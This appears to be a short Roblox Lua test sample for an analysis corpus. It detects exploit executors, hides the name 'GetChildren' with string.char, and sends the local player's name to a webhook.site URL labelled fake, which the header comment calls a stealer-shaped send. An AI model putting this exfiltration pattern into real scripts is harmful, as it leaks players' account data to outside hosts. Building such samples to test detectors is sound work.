-- envmore (31 Dec): the insights block. Checks of the executor (a missing API, Rove's name for another),
-- a probe of a closure, game ids, a stealer-shaped send of an account value, a string the source hides.
local exec = identifyexecutor and identifyexecutor()
local has_syn = syn ~= nil
local req = http_request or request
print("EM_01", exec, has_syn, iscclosure(print))
local lp = game:GetService("Players").LocalPlayer
local name = lp.Name
local key = string.char(71, 101, 116) .. "Children"
local kids = game[key](game)
print("EM_02", game.PlaceId, #kids > 0)
local body = game:GetService("HttpService"):JSONEncode({u = name, e = exec})
pcall(req, {Url = "https://webhook.site/00000000-rove-corpus-fake", Method = "POST", Body = body})
print("EM_03 end")
